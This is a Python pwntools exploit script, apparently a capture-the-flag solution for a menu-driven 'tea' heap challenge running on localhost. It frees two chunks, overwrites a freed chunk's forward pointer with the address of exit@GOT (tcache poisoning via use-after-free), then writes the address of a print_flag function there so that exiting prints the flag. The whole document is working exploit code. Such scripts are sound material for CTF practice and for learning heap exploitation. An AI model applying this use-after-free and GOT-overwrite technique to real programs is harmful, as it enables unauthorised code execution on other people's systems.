from pwn import *

context.terminal = ["tmux", "splitw", "-h"]

def spill_tea(msg: bytes):
    r.recvuntil(b"> ")
    r.sendline(b"3")
    r.recvuntil(b"(max 47 chars)\n")
    r.sendline(msg)

def remove_tea(idx: bytes):
    r.recvuntil(b"> ")
    r.sendline(b"5")
    r.recvuntil(b"Tea index: ")
    r.sendline(idx)

def update_tea(idx: bytes, msg: bytes):
    r.recvuntil(b"> ")
    r.sendline(b"4")
    r.recvuntil(b"Tea index: ")
    r.sendline(idx)
    r.recvuntil(b"plz:\n")
    r.sendline(msg)

def exit_tea():
    r.recvuntil(b"> ")
    r.sendline(b"1")

EXIT_GOT = 0x403988
PRINT_FLAG = 0x401654

r = remote("localhost", 1337)
# Create two teas
spill_tea(b"a")
spill_tea(b"b")
# Free them!
remove_tea(b"1")
remove_tea(b"0")
# Overwrite fd ptr
update_tea(b"0", p64(EXIT_GOT)[:3])
# Get control of malloc return value
spill_tea(b"c")
# Write print_flag to exit@got.plt
spill_tea(p64(PRINT_FLAG)[:3])
# Exit (print_flag)
exit_tea()
# Profit :)
r.interactive()
